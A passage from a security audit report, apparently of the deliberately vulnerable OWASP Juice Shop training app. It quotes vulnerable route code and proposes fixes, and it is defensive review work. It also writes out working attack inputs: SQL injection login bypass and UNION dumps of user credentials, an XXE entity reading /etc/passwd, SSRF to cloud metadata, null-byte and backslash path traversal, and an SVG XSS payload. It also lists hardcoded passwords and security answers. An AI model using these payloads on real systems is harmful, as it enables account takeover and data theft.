- **Explanation**: The allow-list used in the default branch (lines 36‑41) is completely bypassed when `?fields=` is supplied: the requested names are copied straight out of the internal user object with no whitelist. Calling `GET /rest/user/current?fields=password` (or `id,email,password,totpSecret,delta,privacyConsentGiven,activeLastLoginIp,` …) returns the persisted credential hash and any other internal account attribute in the JSON response. The exposed password hash can be cracked offline to recover the plaintext password, and the endpoint becomes an oracle for internal schema/data that was intentionally excluded from the default payload (the code even flags this via `passwordHashLeakChallenge`). Any XSS, shoulder-surfing, log/proxy caching or browser-history leak of this URL then directly leaks credentials.

## routes/dataErasure.ts

### [HIGH] Local File Inclusion via user‑controlled `layout` render path (CWE‑22 path traversal → arbitrary file read)
- **File**: `routes/dataErasure.ts:104`
- **CWE**: CWE-22
- **Evidence**:
```ts
        if (req.body.layout && utils.isChallengeEnabled(challenges.lfrChallenge)) {
          const filePath: string = path.resolve(req.body.layout).toLowerCase()
          const isForbiddenFile: boolean = (filePath.includes('ftp') || filePath.includes('ctf.key') || filePath.includes('encryptionkeys'))
          if (!isForbiddenFile) {
            res.render('dataErasureResult', {
              ...req.body,
              ...themeVars
            }, (error, html) => {
              if (!html || error) {
                next(new Error(error.message))
              } else {
                const sendlfrResponse: string = html.slice(0, 100) + '......'
                res.send(sendlfrResponse)
```
- **Explanation**: `req.body.layout` is taken verbatim from the POST body, passed through `path.resolve()` (which happily accepts absolute paths and `../` segments) and then used as the *view/template path* that Express resolves and renders on the server. Any authenticated user can therefore read arbitrary files reachable by the process, e.g. `{"layout": "/etc/passwd"}`, `{"layout": "../../package.json"}`, `{"layout": ".env"}`, `{"layout": "../../config/custom-environment-variables.json"}` or SSH keys in the home directory; the first 100 characters of the rendered file content are returned in the HTTP response, leaking credentials, connection strings and internal paths. The protection is a substring blacklist (`ftp`, `ctf.key`, `encryptionkeys`) applied only to the *lowercased resolved string*, which is not a security control: it only hides three specific names, does not restrict the reader to an intended directory, and is trivially worked around for everything else on the filesystem. Because the included file is additionally compiled/rendered by the template engine, inclusion of attacker-influenced or template-syntax-containing files can escalate beyond information disclosure toward server-side template injection.

### [MEDIUM] Missing security-answer verification / CSRF protection on destructive account-deletion endpoint
- **File**: `routes/dataErasure.ts:74`
- **CWE**: CWE-352
- **Evidence**:
```ts
router.post('/', (req: Request<Record<string, unknown>, Record<string, unknown>, DataErasureRequestParams>, res: Response, next: NextFunction): void => {
  void (async () => {
    const loggedInUser = security.authenticatedUsers.get(req.cookies.token)
    if (!loggedInUser) {
      next(new Error('Blocked illegal activity by ' + req.socket.remoteAddress))
      return
    }

    try {
      await PrivacyRequestModel.create({
        UserId: loggedInUser.data.id,
        deletionRequested: true
      })

      res.clearCookie('token')
```
- **Explanation**: The handler declares `securityAnswer` in `DataErasureRequestParams` and the corresponding GET form asks the user to answer a security question as a step-up check before the irreversible GDPR erasure — yet the answer is never compared to `SecurityAnswerModel`; the request is accepted on the strength of the `token` cookie alone. Any request that carries the session cookie is sufficient to permanently trigger deletion of the account, so (a) a leaked/guessable token immediately yields unrecoverable account destruction with no second factor, and (b) because the endpoint is a state-changing POST driven purely by cookies with no CSRF token or `SameSite`/origin check, an attacker can fire the deletion from a victim's browser via a cross-site form (`<form action="/rest/data-erasure" method="post">`), giving a one-click, irreversible destructive action against any logged-in user.

## routes/fileServer.ts

### [HIGH] Extension allowlist bypass via poison null byte (validation/normalization mismatch)
- **File**: `routes/fileServer.ts:26`
- **CWE**: CWE-20

**Evidence**:
```ts
  function verify (file: string, res: Response, next: NextFunction) {
    if (file && (endsWithAllowlistedFileType(file) || (file === 'incident-support.kdbx'))) {
      file = security.cutOffPoisonNullByte(file)

      challengeUtils.solveIf(challenges.directoryListingChallenge, () => { return file.toLowerCase() === 'acquisitions.md' })
      verifySuccessfulPoisonNullByteExploit(file)

      res.sendFile(path.resolve('ftp/', file))
```
```ts
  function endsWithAllowlistedFileType (param: string) {
    return param.endsWith('.md') || param.endsWith('.pdf')
  }
```

**Explanation**: The allowlist check is applied to the *raw* request parameter, but the value actually passed to `res.sendFile()` is a *different, post-processed* string produced by `security.cutOffPoisonNullByte()`, which truncates everything from the first `%00` sequence. Because Express percent-decodes route params once, an attacker can send a double-encoded null byte and control both sides of the mismatch, e.g.:

- `GET /rest/file/coupons_2013.md.bak%2500.md` → param `coupons_2013.md.bak%00.md` → passes `endsWith('.md')` → truncated to `coupons_2013.md.bak` → served.
- `GET /rest/file/package.json%2500.md`, `.../encrypt.pyc%2500.md`, `.../suspicious_errors.yml%2500.md`, `.../incident-support.kdbx%2500.md`

This completely defeats the `.md`/`.pdf` restriction and allows any unauthenticated visitor to download arbitrary files from the served directory — source/backup files (`package.json.bak`), promotional coupon codes (`coupons_2013.md.bak`), signature/config material (`suspicious_errors.yml`), compiled bytecode (`encrypt.pyc`) and even the Keepass credential database (`incident-support.kdbx`), whose contents can then be attacked offline. The code even acknowledges these sensitive targets in `verifySuccessfulPoisonNullByteExploit()`, yet they remain downloadable.

### [MEDIUM] Path traversal via unfiltered backslash separator
- **File**: `routes/fileServer.ts:17`
- **CWE**: CWE-22

**Evidence**:
```ts
    if (!file.includes('/')) {
      verify(file, res, next)
    } else {
      res.status(403)
      next(new Error('File names cannot contain forward slashes!'))
    }
```
```ts
        res.sendFile(path.resolve('ftp/', file))
```

**Explanation**: The traversal guard is a blacklist that only rejects the forward slash `/`. Node's `path` module on Windows treats `\` (`%5c`) as a separator as well, and Express decodes `%5c` inside `:file` params, so the guard is bypassed on any Windows deployment. A request such as `GET /rest/file/..%5c..%5cREADME.md` (or `..%5c..%5c..%5csecret.md`) passes the `includes('/')` check and the `.md`/`.pdf` allowlist, and `path.resolve('ftp/', file)` normalizes it to a location *outside* the intended `ftp/` directory. The attacker can then read any `*.md` / `*.pdf` (or, combined with the null-byte truncation above, any filename) anywhere reachable by the server process — project documentation, configuration notes, key/recovery files, or other application directories — with no authentication required. The correct fix is a whitelist/`path.basename()` plus a check that the resolved path stays inside the resolved `ftp/` root (or using `res.sendFile(..., { root: ... })` with a canonicalized-path comparison).

## routes/fileUpload.ts

### [CRITICAL] Zip Slip path traversal allows arbitrary file write
- **File**: `routes/fileUpload.ts:34`
- **CWE**: CWE-22
- **Evidence**:
```javascript
async function extractZipBuffer (buffer: Buffer) {
  const directory = await unzipper.Open.buffer(buffer)
  for (const entry of directory.files) {
    const fileName = entry.path
    const absolutePath = path.resolve('uploads/complaints/' + fileName)
    challengeUtils.solveIf(challenges.fileWriteChallenge, () => { return absolutePath === path.resolve('ftp/legal.md') })
    if (absolutePath.includes(path.resolve('.'))) {
      await pipeline(entry.stream(), fs.createWriteStream('uploads/complaints/' + fileName))
    }
  }
}
```
- **Explanation**: `entry.path` is fully attacker-controlled (it comes from the uploaded ZIP's entry names). It is concatenated directly into `fs.createWriteStream('uploads/complaints/' + fileName)` without any sanitization. A ZIP containing an entry such as `../ftp/legal.md` (or `../server.js`, `../.env`, etc.) causes `path.resolve` to normalize the traversal, and the write escapes the intended `uploads/complaints/` directory. The guard `absolutePath.includes(path.resolve('.'))` is a broken containment check — a naive substring test on the resolved absolute path that still permits traversal to any location inside the application working directory. An attacker can therefore overwrite application source files, configuration, or other sensitive files, leading to data tampering and, when combined with code that is subsequently loaded/executed, remote code execution. This runs whenever `challenges.fileWriteChallenge` is enabled.

### [HIGH] XML External Entity (XXE) injection in XML upload handling
- **File**: `routes/fileUpload.ts:80`
- **CWE**: CWE-611
- **Evidence**:
```javascript
if (((file?.buffer) != null) && utils.isChallengeEnabled(challenges.deprecatedInterfaceChallenge)) { // XXE attacks in Docker/Heroku containers regularly cause "segfault" crashes
  const data = file.buffer.toString()
  try {
    const xmlString = await parseXmlString(data)
    challengeUtils.solveIf(challenges.xxeFileDisclosureChallenge, () => { return (utils.matchesEtcPasswdFile(xmlString) || utils.matchesSystemIniFile(xmlString)) })
    res.status(410)
    next(new Error('B2B customer complaints via file upload have been deprecated for security reasons: ' + utils.trunc(xmlString, 400) + ' (' + file.originalname + ')'))
```
- **Explanation**: The raw bytes of an uploaded `.xml` file (`file.buffer.toString()`) are passed to `parseXmlString()` and the parsed result is inspected for the contents of `/etc/passwd` / `system.ini` (`xxeFileDisclosureChallenge`, `matchesEtcPasswdFile`), which only succeeds if the XML parser resolves external entities. An attacker can submit a document with an external entity (e.g. `<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>` and a reference to `&xxe;`) to read arbitrary local files or perform SSRF via `http://` entities, and the disclosed content is echoed back inside the error message returned to the caller. A "billion laughs"/entity-expansion payload also yields a denial of service (the separate `xxeDosChallenge` path). This executes whenever `challenges.deprecatedInterfaceChallenge` is enabled. (Note: exploitability depends on the entity-resolution settings inside `parseXmlString`, but the surrounding logic is written explicitly around XXE being possible.)

### [MEDIUM] Untrusted YAML parsed inside `node:vm` used as a security sandbox
- **File**: `routes/fileUpload.ts:112`
- **CWE**: CWE-693
- **Evidence**:
```javascript
const sandbox = { yaml, data }
vm.createContext(sandbox)
const yamlString = vm.runInContext('JSON.stringify(yaml.load(data))', sandbox, { timeout: 2000 })
```
- **Explanation**: The code relies on `node:vm` to isolate the parsing of attacker-controlled YAML. Node.js documents that the `vm` module is *not* a security mechanism and can be escaped, so using it as a protection boundary is a concrete weakness rather than a real isolation control. In addition, the sandbox exposes the live `yaml` (js-yaml) module to the evaluated code; if the dependency is an older js-yaml whose `load()` uses an unsafe/full schema, YAML type tags (e.g. `!!js/function`) allow arbitrary code execution during deserialization (CWE-502). Finally, the `{ timeout: 2000 }` option only bounds JavaScript execution, not memory allocated by the parser, so a YAML "bomb"/billion-laughs payload can still exhaust memory before the timeout fires (denial of service). The parsed output is also reflected in the error response, amplifying impact.

## routes/imageCaptcha.ts

### [HIGH] CAPTCHA answer is returned to the client, defeating the challenge
- **File**: `routes/imageCaptcha.ts:24-31`
- **CWE**: CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```
    const imageCaptcha = {
      image: captcha.data,
      answer: captcha.text,
      UserId: user.data.id
    }
    const imageCaptchaInstance = ImageCaptchaModel.build(imageCaptcha)
    await imageCaptchaInstance.save()
    res.json(imageCaptcha)
```
- **Explanation**: The `POST /rest/user/image-captchas` response contains both the rendered SVG and the plaintext `answer`. Any automated client (bot, credential-stuffer, scraper) can simply read `answer` from its own HTTP response and submit it to `verifyImageCaptcha`, so the "anti-automation" control provides no protection at all. An attacker can fully automate account registration, password reset abuse, or bulk data access behind the CAPTCHA gate without any OCR or human interaction.

### [HIGH] CAPTCHA verification succeeds when no CAPTCHA exists (bypass)
- **File**: `routes/imageCaptcha.ts:52-53`
- **CWE**: CWE-287 (Improper Authentication) / CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```
    if (!captchas[0] || req.body.answer === captchas[0].answer) {
      next()
    } else {
```
- **Explanation**: The guard is fail-open: if the query returns no CAPTCHA row for the user in the last 5 minutes, the middleware calls `next()` and the protected route executes. An attacker simply never requests a CAPTCHA (or waits >5 minutes after one) and every protected endpoint guarded by `verifyImageCaptcha` becomes reachable with no answer submitted at all. This makes the anti-automation control trivially skippable.

### [HIGH] Unscoped CAPTCHA lookup: `UserId: undefined` is dropped from the Sequelize WHERE clause
- **File**: `routes/imageCaptcha.ts:41-51`
- **CWE**: CWE-863 (Incorrect Authorization)
- **Evidence**:
```
    const user = security.authenticatedUsers.from(req)
    const UserId = user ? user.data ? user.data.id : undefined : undefined
    const captchas = await ImageCaptchaModel.findAll({
      limit: 1,
      where: {
        UserId,
        createdAt: {
          [Op.gt]: new Date(Date.now() - 300000)
        }
      },
```
- **Explanation**: For unauthenticated requests `UserId` is `undefined`, and Sequelize silently discards `undefined` keys from a `where` object, so the query degrades to "any CAPTCHA created in the last 5 minutes" without any user scoping. Combined with the `!captchas[0]` fail-open branch (and with answers leaked in responses per the finding above), an attacker without any session can obtain/observe a victim's CAPTCHA answer and have their request validated against a CAPTCHA that was never issued to them, or bypass the check entirely when the table happens to be empty. Ownership of a CAPTCHA token is never enforced.

### [MEDIUM] CAPTCHA is never invalidated after use and has no attempt limit (replay / brute force)
- **File**: `routes/imageCaptcha.ts:42-56`
- **CWE**: CWE-294 (Authentication Bypass by Capture-replay)
- **Evidence**:
```
    if (!captchas[0] || req.body.answer === captchas[0].answer) {
      next()
    } else {
      res.status(401).send(res.__('Wrong answer to CAPTCHA. Please try again.'))
    }
```
- **Explanation**: On a successful match the CAPTCHA row is never deleted or marked consumed, and the middleware keeps selecting the newest CAPTCHA created within the last 5 minutes. A single captured/exfiltrated answer (trivially visible, see the leaked `answer` field) can be replayed for the whole 5-minute window across unlimited protected requests. There is also no failure counter or rate limiting, so the 5-character answer can be brute-forced by repeating requests, further weakening the control.

## routes/login.ts

### [CRITICAL] SQL Injection in login authentication query
- **File**: `routes/login.ts:34`
- **File**: `routes/login.ts:34`
- **CWE**: CWE-89
- **Evidence**:
```
    models.sequelize.query(`SELECT * FROM Users WHERE email = '${req.body.email || ''}' AND password = '${security.hash(req.body.password || '')}' AND deletedAt IS NULL`, { model: UserModel, plain: true }) // vuln-code-snippet vuln-line loginAdminChallenge loginBenderChallenge loginJimChallenge
```
- **Explanation**: The `email` field taken directly from the unauthenticated request body is concatenated into a raw SQL statement passed to `sequelize.query()` with no escaping, parameter binding, or validation. An attacker fully controls the string and can terminate the literal to alter the query logic. Supplying `{"email": "admin@juice-sh.op'--", "password": "x"}` produces `... WHERE email = 'admin@juice-sh.op'--' AND password = ...`, which authenticates the attacker as the administrator without knowing any password (authentication bypass, CWE-287). Because the result is returned via `queryResultToJson` and then handed to `security.authorize()` (line 24), the attacker immediately receives a valid JWT/session token for the victim account, giving full account takeover. UNION-based payloads can additionally dump arbitrary tables (password hashes, credit cards, TOTP secrets), and stacked/boolean techniques allow enumeration of the whole database. Note that the password value is hashed before interpolation, so only the `email` parameter is directly exploitable.

### [MEDIUM] Hardcoded credentials / secret values embedded in source
- **File**: `routes/login.ts:59`
- **CWE**: CWE-798
- **Evidence**:
```
    challengeUtils.solveIf(challenges.weakPasswordChallenge, () => { return req.body.email === 'admin@' + config.get<string>('application.domain') && req.body.password === 'admin123' })
    challengeUtils.solveIf(challenges.loginSupportChallenge, () => { return req.body.email === 'support@' + config.get<string>('application.domain') && req.body.password === 'J6aVjTgOpRs@?5l!Zkq2AYnCE@RF$P' })
    challengeUtils.solveIf(challenges.loginRapperChallenge, () => { return req.body.email === 'mc.safesearch@' + config.get<string>('application.domain') && req.body.password === 'Mr. N00dles' })
    challengeUtils.solveIf(challenges.loginAmyChallenge, () => { return req.body.email === 'amy@' + config.get<string>('application.domain') && req.body.password === 'K1f.....................' })
    challengeUtils.solveIf(challenges.dlpPasswordSprayingChallenge, () => { return req.body.email === 'J12934@' + config.get<string>('application.domain') && req.body.password === '0Y8rMnww$*9VFYE§59-!Fg1L6t&6lB' })
```
- **Explanation**: Valid account credentials (including passwords for privileged/service accounts such as `support@`, `mc.safesearch@`, `amy@`, `J12934@`) are hardcoded in the application source rather than sourced from configuration or a secret manager. Anyone with read access to the repository, a leaked build artifact, or a client-side bundle exposing this route logic obtains working login credentials for the deployment, enabling direct authentication as those users and any privileges attached to their roles. These secrets cannot be rotated without a code change and typically spread to every environment where the code is deployed.

## routes/metrics.ts

### [MEDIUM] Uncontrolled Prometheus label cardinality via attacker-controlled upload mimetype
- **File**: `routes/metrics.ts:73`
- **CWE**: CWE-400
- **Evidence**:
```ts
export function observeFileUploadMetricsMiddleware () {
  return ({ file }: Request, res: Response, next: NextFunction) => {
    finished(res, () => {
      if (file != null) {
        res.statusCode < 400 ? fileUploadsCountMetric.labels(file.mimetype).inc() : fileUploadErrorsMetric.labels(file.mimetype).inc()
      }
    })
    next()
  }
}
```
- **Explanation**: `file.mimetype` is derived from the attacker-supplied `Content-Type` of the multipart file part and is therefore fully under attacker control, with no allow‑listing, length limit or sanitisation. Every distinct mimetype string creates a *new* label combination (`file_uploads_count{file_type="…"}` / `file_upload_errors{…}`) that is permanently retained in the `prom-client` registry — there is no cardinality cap and no expiry. An unauthenticated or low‑privileged user can script thousands of uploads with unique `Content-Type: application/x-<random>` values, forcing the process to allocate unbounded in‑memory metric label sets and leading to memory exhaustion / denial of service. The same request burst also inflates the `/metrics` payload that the server must render on every scrape, amplifying the impact.

### [LOW] Metrics endpoint exposed without authentication or access control
- **File**: `routes/metrics.ts:84`
- **CWE**: CWE-306
- **Evidence**:
```ts
export function serveMetrics () {
  return async (req: Request, res: Response, next: NextFunction) => {
    challengeUtils.solveIf(challenges.exposedMetricsChallenge, () => {
      const userAgent = req.headers['user-agent'] ?? ''
      const ignoredUserAgents = config.get<string[]>('challenges.metricsIgnoredUserAgents')
      return !ignoredUserAgents.some((ignoredUserAgent) => userAgent.includes(ignoredUserAgent))
    })
    res.set('Content-Type', register.contentType)
    res.end(await register.metrics())
  }
}
```
- **Explanation**: The handler performs no authentication/authorization check (no session, no admin-role guard, no allow‑list of scrapers). Anyone who can reach the route receives the full registry output produced by `observeMetrics()`, which contains internal business and application data: application release version with parsed `major/minor/patch` labels, registered user counts split by role, total number of orders, feedback and complaints, the cheat score, and the aggregated balance of all users' digital wallets (`${app}_wallet_balance_total`). This gives an unauthenticated attacker reconnaissance material (exact software version for targeted exploit selection, scale of user base and monetary value held) at zero cost, and the endpoint is also trivially rate-limit-bypassable/scrappable in bulk.

## routes/profileImageUrlUpload.ts

### [HIGH] Server-Side Request Forgery (SSRF) in profile image URL fetch
- **File**: `routes/profileImageUrlUpload.ts:24`
- **CWE**: CWE-918
- **Evidence**:
```
      if (req.body.imageUrl !== undefined) {
        const url = req.body.imageUrl
        if (url.match(/(.)*solve\/challenges\/server-side(.)*/) !== null) req.app.locals.abused_ssrf_bug = true
        const loggedInUser = security.authenticatedUsers.get(req.cookies.token)
        if (loggedInUser) {
          try {
            const response = await fetch(url)
```
- **Explanation**: `req.body.imageUrl` is taken directly from the request body and passed unmodified to `fetch()` with no scheme allow-list, no host/IP validation, no block-list of internal ranges, and no restriction on redirect following. Any authenticated user can force the server to issue arbitrary HTTP(S) requests on their behalf, e.g. `{"imageUrl":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}`, `http://127.0.0.1:<port>/admin/...`, or `http://internal-service.internal:8080/`. Because the fetched response body is subsequently persisted and exposed through the statically served uploads directory (`/assets/public/images/uploads/<id>.<ext>`), this is a *full-read* SSRF: the attacker retrieves the internal response bytes and reads them back, enabling cloud metadata credential theft, internal port/service scanning, and hitting unauthenticated internal endpoints that are firewalled from the internet.

### [MEDIUM] Unvalidated remote content written to public web root with attacker-influenced extension (stored XSS via SVG)
- **File**: `routes/profileImageUrlUpload.ts:28`
- **CWE**: CWE-434
- **Evidence**:
```
            const ext = ['jpg', 'jpeg', 'png', 'svg', 'gif'].includes(url.split('.').slice(-1)[0].toLowerCase()) ? url.split('.').slice(-1)[0].toLowerCase() : 'jpg'
            const fileStream = fs.createWriteStream(`frontend/dist/frontend/assets/public/images/uploads/${loggedInUser.data.id}.${ext}`, { flags: 'w' })
            await finished(Readable.fromWeb(response.body as any).pipe(fileStream))
            const user = await UserModel.findByPk(loggedInUser.data.id)
            await user?.update({ profileImage: `/assets/public/images/uploads/${loggedInUser.data.id}.${ext}` })
```
- **Explanation**: The extension (and therefore the MIME type the file is served with) is derived solely from the *attacker-supplied URL string*, and the bytes written come from a fully attacker-controlled remote host with no content-type or magic-byte validation. An attacker can host a payload such as `http://evil.test/x.svg` containing `<svg xmlns="http://www.w3.org/2000/svg" onload="/*...*/"><script>...</script></svg>`; the server stores it and Express static serves it from the application origin as `image/svg+xml`. Requesting `/assets/public/images/uploads/<id>.svg` directly (user IDs are sequential and trivially enumerable, so an attacker can target an admin/victim account index) executes the embedded script in the application's origin, yielding stored XSS with access to session cookies/tokens and the ability to perform authenticated actions.

### [LOW] Unbounded response body streamed to disk (resource-exhaustion DoS)
- **File**: `routes/profileImageUrlUpload.ts:30`
- **CWE**: CWE-400
- **Evidence**:
```
            await finished(Readable.fromWeb(response.body as any).pipe(fileStream))
```
- **Explanation**: The response body is piped to the filesystem with no size limit, no timeout, and no total-transfer deadline. Pointing `imageUrl` at an endpoint that streams an unlimited body (or an intentionally slow "slowloris"-style response) forces the server to keep a request and an open file handle occupied indefinitely and to fill the disk with multi-gigabyte files in `frontend/dist/frontend/assets/public/images/uploads/`, exhausting storage/memory and degrading or crashing the application for all users.

## routes/redirect.ts

### [HIGH] Open redirect via user-controlled `to` query parameter with bypassable prefix-based allowlist

- **File**: `routes/redirect.ts:14`
- **CWE**: CWE-601
- **Evidence**:
```ts
  return ({ query }: Request, res: Response, next: NextFunction) => {
    const toUrl: string = query.to as string
    if (security.isRedirectAllowed(toUrl)) {
      challengeUtils.solveIf(challenges.redirectCryptoCurrencyChallenge, () => { return toUrl === 'https://explorer.dash.org/address/Xr556RzuwX6hg5EGpkybbv5RanJoZN17kW' || toUrl === 'https://blockchain.info/address/1AbKfgvw9psQ41NbLi8kufDQTezwG8DRZm' || toUrl === 'https://etherscan.io/address/0x0f933ab9fcaaa782d0279c300d73750e1311eae6' })
      challengeUtils.solveIf(challenges.redirectChallenge, () => { return isUnintendedRedirect(toUrl) })
      res.redirect(toUrl)
    } else {
      res.status(406)
      next(new Error('Unrecognized target URL for redirect: ' + toUrl))
    }
  }
```
- **Explanation**: The value of the untrusted `to` query parameter is passed verbatim to `res.redirect()`, so the attacker fully controls the `Location` header of the 302 response. The only protection is the external `security.isRedirectAllowed()` predicate; the sibling helper `isUnintendedRedirect()` in this same file reveals the semantics used against the allowlist — plain string prefix matching (`toUrl.startsWith(allowedUrl)`). Prefix matching on URLs is not a safe allowlist technique:

  * `?to=https://<allowed-host>.attacker.tld/` — a domain that merely *begins with* an allowed host string is accepted, yet resolves entirely under attacker control.
  * `?to=https://<allowed-host>@attacker.tld/` and similar userinfo/fragment tricks pass a naive prefix test while the browser navigates to the attacker host.

  Because the redirect originates from the trusted application origin, the resulting link (`/rest/redirect?to=...`) inherits the site's reputation and TLS certificate, making it ideal for credential-phishing pages, OAuth/session-token (`continue`/redirect-parameter) exfiltration, and bypassing allowlist-based security controls (e.g. CSP/connect-src or SSO redirect whitelists) that trust the application's redirect endpoint. The impact is account takeover via phishing or token theft.

  Fix: validate the fully parsed URL and require an exact match against a hard-coded set of absolute `origin + path` values (parse with `new URL(toUrl)` and compare `url.origin` and `url.pathname`), reject protocol-relative (`//`) and unknown schemes, and never fall back to prefix/substring comparisons.

## routes/resetPassword.ts

### [HIGH] New password persisted in cleartext (missing password hashing)
- **File**: `routes/resetPassword.ts:44`
- **CWE**: CWE-256
- **Evidence**:
```
          const user = await UserModel.findByPk(data.UserId)
          if (user) {
            const updatedUser = await user.update({ password: newPassword })
```
- **Explanation**: The route writes the raw value of `body.new` straight into the `password` column of `users`. The imported `security` helper (`../lib/insecurity`) exposes the hashing primitives used everywhere else in the app (e.g. `security.hash`, `security.hmac`), but none of them are applied here, so the credential is stored verbatim in the database. Any subsequent read access to the store — SQL injection elsewhere, a database/backup/`.sqlite` dump leak, an admin dump endpoint, or a developer restoring a production copy — immediately yields usable cleartext passwords for every account that was ever reset through this endpoint, and users typically reuse them elsewhere. Password recovery must hash (slow KDF/bcrypt/argon2) before persisting.

### [HIGH] Hardcoded security-question answers enable full account takeover
- **File**: `routes/resetPassword.ts:58`
- **CWE**: CWE-798
- **Evidence**:
```
  challengeUtils.solveIf(challenges.resetPasswordJimChallenge, () => { return user.id === users.jim.id && answer === 'Samuel' })
  challengeUtils.solveIf(challenges.resetPasswordBenderChallenge, () => { return user.id === users.bender.id && answer === 'Stop\'n\'Drop' })
  challengeUtils.solveIf(challenges.resetPasswordBjoernChallenge, () => { return user.id === users.bjoern.id && answer === 'West-2082' })
  challengeUtils.solveIf(challenges.resetPasswordMortyChallenge, () => { return user.id === users.morty.id && answer === '5N0wb41L' })
  challengeUtils.solveIf(challenges.resetPasswordBjoernOwaspChallenge, () => { return user.id === users.bjoernOwasp.id && answer === 'Zaya' })
  challengeUtils.solveIf(challenges.resetPasswordUvoginChallenge, () => { return user.id === users.uvogin.id && answer === 'Silence of the Lambs' })
```
- **Explanation**: The "shared secrets" that gate the password-reset flow (the security-question answers for Jim, Bender, Bjoern, Morty, Bjoern@OWASP and Uvogin) are literally committed in the application source and therefore publicly known. The reset endpoint trusts exactly this factor: presenting `email` + the matching `answer` is sufficient to set a new password (line 41–46). An attacker who knows a victim's e-mail address can POST `/rest/user/reset-password` with the answer read off from the repository and immediately take over that account — no other ownership proof (token, e-mail link, session) is required. Secrets that act as authentication factors must live in configuration/secret storage, never in code.

### [MEDIUM] Full user record (password hash and TOTP secret) disclosed in reset response
- **File**: `routes/resetPassword.ts:46`
- **CWE**: CWE-200
- **Evidence**:
```
        const user = await UserModel.findByPk(data.UserId)
        if (user) {
          const updatedUser = await user.update({ password: newPassword })
          verifySecurityAnswerChallenges(updatedUser, answer)
          res.json({ user: updatedUser })
```
- **Explanation**: `findByPk()` is called with no `attributes` allow-list, so the returned Sequelize instance carries every column of `users` — including `password` (the stored credential/hash) and `totpSecret` (the 2FA seed). Serialising that object with `res.json({ user: updatedUser })` ships those values to the client. The disclosed password value can be attacked offline / used directly, and the leaked TOTP seed lets an attacker generate valid OTP codes, defeating two-factor authentication for the account. The response must be built from an explicit whitelist (`id`, `username`, `email`) only.

### [MEDIUM] Unthrottled, stateless security-answer verification (brute-forceable reset flow)
- **File**: `routes/resetPassword.ts:41`
- **CWE**: CWE-307
- **Evidence**:
```
      try {
        const data = await SecurityAnswerModel.findOne({
          include: [{
            model: UserModel,
            where: { email }
          }]
        })
        if ((data != null) && security.hmac(answer) === data.answer) {
```
- **Explanation**: The only input validation performed is `!email || !answer` (line 22). There is no rate limiting, no attempt counter, no lockout, and no single-use, server-side challenge token binding the answer submission to a prior "forgot password" step. Because the endpoint can be called directly with an arbitrary e-mail and a guessed answer, an attacker can automate unbounded guesses against the security-question factor; these answers are short, human-memorable strings (several of which are published in this very source file), so the search space is trivially exhaustible, leading to complete credential takeover of any account whose answer is guessable. Additionally, the `===` comparison of the MAC against the stored value is a non-constant-time string compare, which is another (weaker) side channel on the same check.

## routes/search.ts

### [CRITICAL] SQL Injection via unsanitized string interpolation in product search
- **File**: `routes/search.ts:23`
- **CWE**: CWE-89
- **Evidence**:
```
    let criteria: any = req.query.q === 'undefined' ? '' : req.query.q ?? ''
    criteria = (criteria.length <= 200) ? criteria : criteria.substring(0, 200)
    models.sequelize.query(`SELECT * FROM Products WHERE ((name LIKE '%${criteria}%' OR description LIKE '%${criteria}%') AND deletedAt IS NULL) ORDER BY name`) // vuln-code-snippet vuln-line unionSqlInjectionChallenge dbSchemaChallenge
```
- **Explanation**: The raw HTTP query parameter `q` is concatenated directly into a SQL string passed to `models.sequelize.query()`. The only "sanitization" is a length truncation to 200 characters, which does not prevent injection at all — an attacker only needs ≤200 characters to break out of the `LIKE '%...%'` literal. Since the query is built from user input and the underlying driver executes it verbatim, an attacker can terminate the statement context and append arbitrary SQL, e.g. `q=%' UNION SELECT sql,name,description,price,delta,image,createdAt,updatedAt,id,deletedAt from sqlite_master--` to exfiltrate the entire database schema (the `dbSchemaChallenge` check on line 45 is literally there to detect this), or `q=%') UNION SELECT id,email,password,... FROM Users--` to dump all credentials/password hashes, and further modify/delete data (SQLite/Sequelize permit stacked statements depending on driver configuration). Impact is full confidentiality (and potentially integrity/availability) loss over an unauthenticated endpoint. The fix is to use bind parameters, e.g. `query('SELECT * FROM Products WHERE (name LIKE ? OR description LIKE ?) AND deletedAt IS NULL ORDER BY name', { replacements: [`%${criteria}%`, `%${criteria}%`] })` or Sequelize's `Op.like` / `literal` APIs.

### [MEDIUM] Unhandled error object dereference leads to lost error context / potential request hang
- **File**: `routes/search.ts:72-74`
- **CWE**: CWE-755
- **Evidence**:
```
      }).catch((error: ErrorWithParent) => {
        next(error.parent)
      })
```
- **Explanation**: The catch block assumes the rejected error is an instance of the locally declared `ErrorWithParent` and that `parent` is populated. `ErrorWithParent.parent` is typed `Error | undefined` and is never assigned anywhere in this file, so any real Sequelize/driver rejection (which is a plain `Error`, with `parent === undefined`) results in `next(undefined)`. Express then treats the value as falsy and does not route it to the error handler, so the request is neither answered nor properly errored — the client connection hangs until timeout, and genuine failure information is silently discarded. Because SQL errors are exactly what an injection attacker provokes, this also masks probing attempts (e.g. syntax errors from injected payloads) from logging/monitoring, hindering detection of the SQL injection above. The handler should pass the original error (or a normalized one) via `next(error instanceof ErrorWithParent && error.parent ? error.parent : error)`.

## routes/showProductReviews.ts

### [CRITICAL] NoSQL/JavaScript code injection via unsanitized `$where` clause
- **File**: `routes/showProductReviews.ts:36`
- **File**: `routes/showProductReviews.ts:31`
- **CWE**: CWE-943 (with CWE-94 code-injection impact)
- **Evidence**:
```
    // Truncate id to avoid unintentional RCE
    const id = !utils.isChallengeEnabled(challenges.noSqlCommandChallenge) ? Number(req.params.id) : utils.trunc(req.params.id, 40)
```
```
    db.reviewsCollection.find({ $where: 'this.product == ' + id }).then((reviews: Review[]) => {
```
- **Explanation**: The unauthenticated route parameter `req.params.id` is concatenated directly into the string passed to MongoDB's `$where` operator. `$where` is evaluated as server-side JavaScript on the database engine for every candidate document, so any JavaScript the attacker writes becomes part of an expression executed by the database. The only "sanitizer" is `utils.trunc(req.params.id, 40)`, which merely limits the payload length and does nothing to neutralize JS metacharacters (`'`, `|`, `&`, `;`, `(`, `)`, `.`), so it is trivially bypassable.

  Exploitation examples:
  - `GET /rest/products/search/0||this.likedBy.length>0` changes the query semantics; `0||true` makes the filter match every review, allowing enumeration of reviews for products the attacker cannot otherwise address.
